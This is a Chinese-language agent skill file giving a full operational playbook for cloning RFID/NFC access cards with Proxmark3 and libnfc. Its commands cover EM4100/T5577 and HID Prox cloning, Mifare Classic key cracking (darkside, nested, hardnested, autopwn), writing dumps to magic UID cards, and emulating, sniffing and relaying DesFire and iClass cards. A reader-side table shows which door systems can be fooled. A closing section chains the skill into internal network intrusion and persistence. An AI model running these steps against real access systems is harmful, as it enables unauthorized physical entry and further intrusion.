---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-hardware-rfid-nfc-clone-skill
description: "RFID/NFC 门禁卡识别与复制｜RFID/NFC 门禁卡识别与复制：125kHz EM4100/T5577、13.56MHz Mifare Classic、DesFire/iClass/HID Prox 的读卡、密钥恢复与写卡模拟。当拿到门禁卡/工牌、需要复制或模拟凭证、判断读卡器只读 UID 还是需认证时使用此 Skill。"
metadata:
  tags: "rfid,nfc,门禁卡识别与复制,fujiang,aboutsecurity,skills,hardware,rfid-nfc-clone,skill,md,125khz,em4100,t5577,13,56mhz,mifare,classic,desfire,iclass,hid"
  category: "fujiang"
---

# RFID/NFC 门禁卡识别与复制

门禁卡复制只有三条真实路径：**低频整卡复制**（EM4100/HID Prox，无认证，写入 T5577 即完成）、**高频 UID+扇区复制**（Mifare Classic，需先恢复密钥再整卡 dump/写入）、**高频模拟与中继**（DesFire/CPU/iClass，无离线复制，只能模拟 UID+ATS 或嗅探/中继）。先判频段，再判认证方式，最后才谈写卡——顺序反了会浪费大量时间在不可克隆的卡上。

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| 卡片表面印 `EM4100`/`T5577`/`HID Prox`，或卡厚明显、无芯片纹路 | 125kHz 低频 ID 卡 | Phase 1 用 `lf search` 读卡 |
| 手机 NFC 能读出但无响应/无应用，卡面有 Mifare 标志 | 13.56MHz Mifare Classic | Phase 1 用 `hf search` + `hf 14a info` |
| `hf 14a info` 返回 SAK `0x20` 且带 ATS | ISO14443-4（DesFire/CPU 卡） | 直接走 Phase 6，不做密钥恢复 |
| `hf 14a info` 返回 SAK `0x28`/`0x38` 且 ATQA `0x0344` | HID iClass（PicoPass） | Phase 6，需 iClass 密钥 |
| 卡面有照片/国徽/银行/社保标识，带金属触点 | CPU 卡（PBOC/社保） | 物理复制不可行，改评估中继 |
| 读卡器为 13.56MHz 面板但刷卡要停顿 1-2 秒 | 读卡器在做扇区认证 | 必须 dump 出扇区 0 之后的密钥 |

## 频段与卡型对照

| 频段/协议 | 典型卡型 | 容量 | 认证 | 可克隆性 | 主要工具 |
|-----------|----------|------|------|----------|----------|
| 125kHz（LF，ASK/FSK） | EM4100/EM4200 | 64bit（10 组半字节） | 无 | 拿到 UID 即可写 T5577 | Proxmark3 `lf em`、T5577 空白卡 |
| 125kHz（LF，可写） | T5577/T5557 | 224bit 可配置 | 无 | 万能卡，可反复改配置 | `lf t55xx` |
| 125kHz（LF，专有） | HID Prox 26/35/37bit、AWID、Indala | 26-40bit | 无 | 可整卡克隆（需解出 Wiegand 位） | `lf hid read/clone` |
| 13.56MHz ISO14443A | Mifare Classic 1K（SAK 0x08） | 16 扇区×4 块 | Crypto1 挑战响应 | 有密钥后可整卡复制 | Proxmark3/mfoc/mfcuk |
| 13.56MHz ISO14443A | Mifare Classic 4K（SAK 0x18） | 40 扇区（32×4+8×16） | Crypto1 | 同上，注意 16 块扇区寻址 | `--4k` 参数 |
| 13.56MHz ISO14443A | Mifare Ultralight/DESFire Light | 48B- | 部分无认证 | Ultralight 可整卡复制；DESFire Light 需密钥 | `hf mfu` / `hf mfdes` |
| 13.56MHz ISO14443A | DESFire EV1/EV2/EV3 | 2-8KB | AES/DES 3-pass，逐文件密钥 | 无法离线复制 | `hf mfdes`（仅枚举/认证） |
| 13.56MHz ISO14443A | CPU 卡（PBOC2.0/3.0、社保、居住证） | 大 | 卡片内部 RSA/国密运算 | 无法复制 | 仅 APDU 交互与嗅探 |
| 13.56MHz ISO15693 | ICODE、部分图书/资产标签 | 256B+ | 通常无 | 可复制（需 ISO15693 卡） | `hf 15` |
| 13.56MHz ISO14443B | HID iClass（部分 SE）、身份证 | 大 | 三阶段认证（iClass） | 有 master key 可解，无 key 只能嗅探 | `hf iclass` |

## 决策树

```text
拿到一张卡
├─ 不知道频段
│   └─ proxmark3: hw tune -> lf search -> hf search（两个都跑，别猜）
├─ 低频命中（EM 410x / HID Prox / Indala）
│   ├─ EM4100 -> lf em 410x_read -> 取 10 位十六进制 UID
│   │   └─ 写 T5577：lf em 410x_write <UID> 1 -> 再 lf em 410x_read 回读校验
│   ├─ HID Prox -> lf hid read -> 记 Wiegand 原始位 + FC/CN
│   │   └─ lf hid clone -r <raw hex>（T5577 需先 lf t55xx wipe）
│   └─ 读不出 -> hw tune 看天线电压；贴近卡面中心重试；换 125k 天线
├─ 高频命中（ISO14443A）
│   ├─ hf 14a info 出 SAK 0x08/0x18 -> Mifare Classic
│   │   ├─ 有已知密钥 -> hf mf chk / hf mf nested / hardnested 打全扇区
│   │   ├─ 无任何密钥 -> hf mf autopwn（内含 darkside/nested/hardnested 组合）
│   │   ├─ 全扇区密钥齐 -> hf mf dump -> hf mf view 解析
│   │   └─ 写卡：Gen1a 用 hf mf cload；Gen2/普通 UID 卡用 hf mf restore
│   ├─ SAK 0x20（带 ATS）-> DesFire/CPU
│   │   ├─ hf mfdes info 能出应用列表 -> 记录 AID，评估默认密钥
│   │   └─ APDU 直接 6A81/6982 -> 只能模拟 UID+ATS 或嗅探中继
│   └─ SAK 0x28/0x38 + ATQA 0x0344 -> iClass
│       ├─ 有 master key -> hf iclass dump -k
│       └─ 无 key -> hf iclass reader 记 CSN，改走模拟/嗅探
└─ 读卡器侧判定
    ├─ 换一张同频空白卡也能开门 -> 只校验 UID
    ├─ 空白卡不开、原卡开 -> 有扇区认证或后台校验
    └─ 原卡能开但模拟卡不开 -> 卡片有动态挑战（CPU/DesFire），走中继
```

## Phase 1: 识别频段与卡型

先确认设备与天线正常，否则后面所有"读不出"都是假阴性。`hw tune` 看 125kHz 与 13.56MHz 的电压与相位，低于 20V 说明天线没接好或环境金属干扰。

```bash
# 进入 Proxmark3 客户端（Iceman 分支）
proxmark3 /dev/ttyACM0
# Windows: proxmark3 COM5

# 固件与硬件信息，确认支持的命令集
hw version
hw tune

# 低频扫（EM4100 会直接打印 UID）
lf search
lf em 410x_read

# 高频扫（会尝试 ISO14443A/B、15693、iClass）
hf search
hf 14a info
```

判据：
- `lf search` 打印 `EM 410x ID 1122334455` -> 低频 EM 系列，直接进 Phase 2。
- `hf 14a info` 打印 `UID: ...` + `SAK: 08` -> Mifare Classic 1K，进 Phase 3。
- `hf 14a info` 打印 `SAK: 20` 且 `ATS` 非空 -> ISO14443-4，进 Phase 6。
- 两个 search 都无输出 -> 先 `hw tune` 排除天线，再考虑 15693（`hf 15 reader`）或铁电/磁条卡。

## Phase 2: 低频卡复制（EM4100 / HID Prox）

低频卡没有密码学，读出来就是全部秘密。EM4100 的 UID 是 10 个十六进制字符（40bit，前 8bit 为版本/厂商），T5577 写入时必须同时写配置块，否则调制方式不对、门禁读不到。

```bash
# 读 EM4100
lf search
lf em 410x_read
# 输出形如: EM 410x ID 0F0A1B2C3D

# 直接把 UID 写进 T5577 空白卡（第 2 参数 1 表示写配置块）
lf em 410x_write 0F0A1B2C3D 1

# 手动写：先擦，再写配置块与两个数据块
lf t55xx detect
lf t55xx wipe
lf t55xx write b 0 d 00148040
lf t55xx write b 1 d 0F0A1B2C
lf t55xx write b 2 d 3D000000

# HID Prox（26bit Wiegand）
lf hid read
lf hid clone -r 2006ec0c86
```

判据：
- 写完立刻 `lf em 410x_read` 回读，UID 与源卡一致才算成功（T5577 有写保护位，写失败会静默）。
- `lf t55xx detect` 报 `Chipset... could not detect` -> 卡不在天线中心或已被 `lf t55xx protect` 锁死。
- HID Prox 读到 `HID Prox TAG ID: 2006ec0c86 (26)` 后，`-r` 必须用原始 hex 而不是 FC/CN 十进制，否则位序反转。

## Phase 3: Mifare Classic 密钥恢复

Mifare Classic 的 Crypto1 已被完全攻破，但所有攻击都需要**至少一个已知密钥**作为起点（hardnested 的硬前提），或依赖卡片实现缺陷（darkside 需要卡支持，国产卡常不支持）。顺序永远是：默认密钥字典 -> darkside -> nested -> hardnested。

```bash
# 1) 先试默认密钥（一把钥匙开全部扇区）
hf mf chk --1k -f /usr/share/proxmark3/dictionaries/mfc_default_keys.dic
hf mf chk *1 ? d

# 2) 无默认密钥，试 darkside（需要卡片有 nonce 漏洞）
hf mf darkside

# 3) 已知扇区 0 的 Key A，用 nested 拿其他扇区
hf mf nested --1k --blk 0 -a -k FFFFFFFFFFFF --tblk 4 --ta

# 4) nested 失败（新卡/国产卡抗 nested），用 hardnested（需已知一个密钥）
hf mf hardnested --blk 0 -a -k FFFFFFFFFFFF --tblk 4 --ta

# 5) 一条命令跑完全部组合
hf mf autopwn

# Linux + libnfc 侧（ACR122U/PN532）
mfoc -O dump.mfd
mfcuk -C -R 0:A -s 250 -S 250 -v 3
```

判据：
- `hf mf chk` 输出表格里某扇区 `A|FFFFFFFFFF  | 1| 1|` -> 该扇区两把密钥都拿到。
- `hardnested` 结束打印 `found key: A FFFFFFFFFFFF` 且 `Time to gather nonces` 正常 -> 该扇区解出。
- `mfoc` 打印 `Auth with all sectors succeeded` -> 16 扇区密钥全齐，可 dump。
- 反复 `darkside` 返回 `Card is not vulnerable to darkside attack` 且无任何默认密钥 -> 该卡不可离线恢复，转 Phase 6 的模拟/嗅探。

## Phase 4: dump 解析

`hf mf dump` 产出两个文件：`dumpdata.bin`（1024/4096 字节数据）与 `dumpkeys.bin`（每扇区 12 字节密钥）。门禁系统通常只看 block 0 的 UID/SAK/ATQA，业务数据在扇区 1 之后；改卡号时改 block 0 即可，但**扇区 0 的 trailer（block 3）不能乱动**，否则整卡锁死。

```bash
# 整卡 dump（需要密钥齐全；--1k/--4k 必须匹配）
hf mf dump --1k
hf mf dump --1k -k FFFFFFFFFFFF

# 单块读，验证密钥与数据
hf mf rdbl --blk 0 -k FFFFFFFFFFFF --type A

# 解析 dump（Iceman 内置视图，直接给 access rights）
hf mf view -f dumpdata.bin
hf mf view -f dumpdata.bin -k dumpkeys.bin

# 十六进制看 block 0
xxd -g1 -l 16 dumpdata.bin
```

block 0 结构（16 字节）：

| 偏移 | 长度 | 字段 | 说明 |
|------|------|------|------|
| 0x00-0x03 | 4 | UID | 卡号，克隆时唯一必须改的字段 |
| 0x04 | 1 | BCC | UID 四字节 XOR 校验，改 UID 必须同步改 |
| 0x05 | 1 | SAK | `08`=1K，`18`=4K，`00/09`=Mini，`20`=ISO14443-4 |
| 0x06-0x07 | 2 | ATQA | 小端，1K 常见 `00 04`，4K 常见 `02 00` |
| 0x08-0x0F | 8 | 厂商数据 | 通常全 0，部分卡含批次号 |

扇区 trailer（每扇区最后一块）结构：`KeyA(6) | Access Bits(3) | GPB(1) | KeyB(6)`，这 3 个字节就是 access bits（C1C2C3 权限位）。默认传输配置为 `FF FF FF FF FF FF | FF 07 80 | 69 | FF FF FF FF FF FF`，此时数据块用 Key A 可读写。`hf mf view` 会直接打印每块的 `R/W/I` 权限，不要手算 C1C2C3。

判据：
- `xxd` 第一行 `... 08 00 04` 出现在偏移 5-7 -> 标准 1K 卡，SAK/ATQA 正常。
- `hf mf view` 显示 `Access rights ( R / W / I )  Key A|B` 且数据块为 `A|A` -> 可用 Key A 直接写。
- 某个数据块显示 `never` -> 该块被设为不可读，只能靠密钥恢复后的原始 dump 写入，无法读内容。

## Phase 5: 写入空白卡

UID 卡分两种，买错就白折腾：**Gen1a（UFUID/魔术卡）** 的 block 0 可直接写，支持 `cload` 整卡写入；**Gen2（CUID/FUID）** 只能通过 `wrbl` 写 block 0 的 UID/BCC，且部分型号出厂已锁。普通 Mifare Classic 卡 block 0 是 OTP，永远写不了。

```bash
# 判定手上的卡是不是 UID 卡：能改 block 0 就是
hf mf csetuid -u 11223344
hf mf rdbl --blk 0 -k FFFFFFFFFFFF --type A

# Gen1a：整卡克隆（先 csetuid 唤醒魔术指令）
hf mf cload -f dumpdata.bin

# Gen2：按块写（只改 block 0 的 UID+BCC）
hf mf wrbl --blk 0 -k FFFFFFFFFFFF --type A -d 11223344810804006263646566676869

# 有密钥时逐扇区恢复
hf mf restore --1k -f dumpdata.bin -k FFFFFFFFFFFF

# 模拟（不开门时用来验证读卡器逻辑）
hf mf sim --1k -u 11223344 -t
hf 14a sim -t 1 -u 11223344
```

判据：
- `hf mf rdbl --blk 0` 回读到新 UID -> UID 卡可写，进整卡写入。
- `cload` 报 `Card didn't accept the write` -> 是 Gen2 卡，改用 `wrbl` 逐块。
- `wrbl` 报 `Write ( fail )` -> block 0 已锁或卡是普通卡，只能换卡。
- 写完用 `hf mf view` 对比源 dump，全 64 块一致才算克隆完成。

## Phase 6: DesFire / CPU / iClass

这三类没有"复制"这个概念：DesFire 用 AES 三遍认证并按文件授权，CPU 卡在卡内做 RSA/国密运算，iClass 用三阶段挑战响应。能做的是**枚举默认密钥**、**模拟 UID+ATS 骗过只查卡号的读卡器**、**嗅探读卡器与卡之间的明文 APDU**。

```bash
# DesFire：枚举应用与密钥集
hf mfdes info
hf mfdes enum
hf mfdes chk -f /usr/share/proxmark3/dictionaries/desfire_default_keys.dic
hf mfdes mad

# CPU 卡：看 SAK/ATS，发 SELECT 看是否 6A81/6982 拒绝
hf 14a info
hf 14a raw -s -c 00A4040008A00200000000010100

# iClass：读 CSN、枚举密钥、dump（需 master key）
hf iclass reader
hf iclass chk -f /usr/share/proxmark3/dictionaries/iclass_default_keys.dic
hf iclass dump -k 0x0000000000000000
hf iclass sim -t 3

# 嗅探读卡器与卡之间的交互（把天线夹在中间）
hf 14a sniff
hf sniff
```

判据：
- `hf mfdes chk` 命中 -> 该应用使用默认密钥，可继续枚举文件与读数据。
- `hf 14a raw` 返回 `6A81`（功能不支持）或 `6982`（安全状态不满足）-> 卡片强制认证，离线复制不可行。
- `hf iclass dump` 打印 `CSN: ... Config: ...` 完整块 -> master key 有效，可写 iClass 卡（需对应空白卡）。
- 只能 `hf 14a sniff` 抓到 `0A 01 02 ...` 之类卡片随机数而无密钥 -> 走中继方案：两张 Proxmark3 一读一仿，或手机 NFC 主机卡模拟。

## 门禁系统侧判据

| 观察 | 含义 | 对应动作 |
|------|------|----------|
| 空白 UID 卡改成一模一样的 UID 就能开门 | 只校验 UID | 低频/UID 克隆即可，无需扇区密钥 |
| 改 UID 不开门、原卡开门 | 校验扇区数据或后台卡号+密钥 | 必须完整 dump 后整卡写入 |
| 模拟卡（`hf mf sim`）能开门 | 读卡器只读 UID，不校验 Crypto1 | 手机 NFC 模拟即可长期使用 |
| 模拟卡不开、原卡开 | 读卡器做了认证或读动态数据 | 需真实卡或中继 |
| 刷卡后门锁延迟 2 秒以上才响应 | 读卡器在联网查后台 | 卡号需在后台库内，改卡号无效 |
| 同一张卡刷两次，第二次失败 | 卡片有计数器/防重放 | 复制卡只能一次性使用 |

## 载荷速查

| 场景 | 命令 | 说明 |
|------|------|------|
| 判频段 | `lf search` / `hf search` | 两个都跑，不要凭卡面猜 |
| 天线自检 | `hw tune` | 125k 电压 <20V 说明天线异常 |
| 读 EM4100 | `lf em 410x_read` | 输出 10 位 hex UID |
| 写 EM4100 到 T5577 | `lf em 410x_write 0F0A1B2C3D 1` | 第二参数 1 = 写配置块 |
| 擦 T5577 | `lf t55xx wipe` | 写卡前必做 |
| 读 HID Prox | `lf hid read` | 记 raw hex，不是 FC/CN |
| 默认密钥 | `hf mf chk --1k -f keys.dic` | 先字典，成本最低 |
| 全自动密钥恢复 | `hf mf autopwn` | 内部按 darkside→nested→hardnested 降级 |
| 已知一钥恢复 | `hf mf hardnested --blk 0 -a -k <KEY> --tblk 4 --ta` | 前提：已有该扇区密钥 |
| 整卡 dump | `hf mf dump --1k` | 生成 dumpdata.bin + dumpkeys.bin |
| 写 UID 卡（Gen1a） | `hf mf cload -f dumpdata.bin` | 整卡覆盖 |
| 写 UID 卡（Gen2） | `hf mf wrbl --blk 0 -k <KEY> --type A -d <32hex>` | 含 UID+BCC |
| 模拟 | `hf mf sim --1k -u 11223344 -t` | 验证读卡器是否只读 UID |
| libnfc 读卡 | `mfoc -O dump.mfd` | 需 ACR122U/PN532 |

## 常见坑与误判

- **UID 卡兼容性**：Gen1a 与 Gen2 指令集不同，`cload` 只对 Gen1a 有效；买卡时确认型号（UFUID/CUID/FUID 各不同），Gen2 写 block 0 后部分读卡器会因 BCC 未更新而拒读。
- **扇区 0 可写性**：普通 Mifare Classic 的 block 0 是出厂 OTP，`wrbl` 必然失败；这不是密钥问题，换卡即可。
- **天线距离与姿态**：13.56MHz 有效距离 1-3cm，必须贴在 Proxmark3 天线中心；低频天线要横向扫过卡面，卡边缘常比中心读得更好。
- **`--1k` 与 `--4k` 混用**：4K 卡用 `--1k` 只能读前 16 扇区，第 16 扇区起是 16 块结构，`restore` 会错位覆盖并锁死扇区 15 的 trailer。
- **写前不 `wakeup`**：Gen2 卡写入前需 `hf 14a` 层唤醒，直接 `wrbl` 有时报 `Card not found`，先 `hf search` 再写。
- **`hf mf sim` 的 ATQA/SAK 不匹配**：默认模拟 1K（ATQA 0004/SAK 08），目标若为 4K 必须加 `--4k`，否则读卡器直接丢卡。
- **省电模式/金属卡套**：卡套内铝箔会屏蔽 13.56MHz，现场测试必须取出卡片。
- **门禁后台比对**：很多系统卡号入库是"8 位十进制"（Wiegand 转换后），直接抄 hex 会得到错误卡号，需 `lf em 410x_read` 后按 `UID→Wiegand 26` 换算。
- **固件差异**：官方固件与 Iceman 固件命令不同（`hf mf chk` 参数、`--1k` 开关在旧版不存在），`hw version` 先确认分支，命令报 `invalid command` 时去 `help` 里查实际语法。

## 与其他 Skill 的衔接

- 前置：`firmware-analysis`（门禁控制器/读卡器固件里常有卡号白名单与默认通信密钥）、`internal-recon`（门禁系统作为内网资产清点入口）。
- 后续：拿到控制器管理面 -> `web-vuln-scan`、`401-403-bypass`；从门禁网口接入内网 -> `internal-recon`、`network-poisoning-attack`；需要长期驻留 -> `persist-maintain`。
- 横向：`ot-ics-attack`（同为物理层专有协议的分析思路）、`supply-chain-audit`（门禁系统供应链组件版本）。

## 参考

- Proxmark3 Iceman 分支命令手册：`proxmark3` 客户端内 `help`、`hf mf help`、`lf em help`
- Mifare Classic 密钥恢复原理：nested attack（基于 PRNG 线性）、hardnested（基于非ce 位枚举）、darkside（基于 nonce 校验缺陷）
- libnfc 工具集文档：`mfoc`、`mfcuk`、`nfc-mfclassic` 的 man page
- 门禁 Wiegand 26/34 位编码换算表
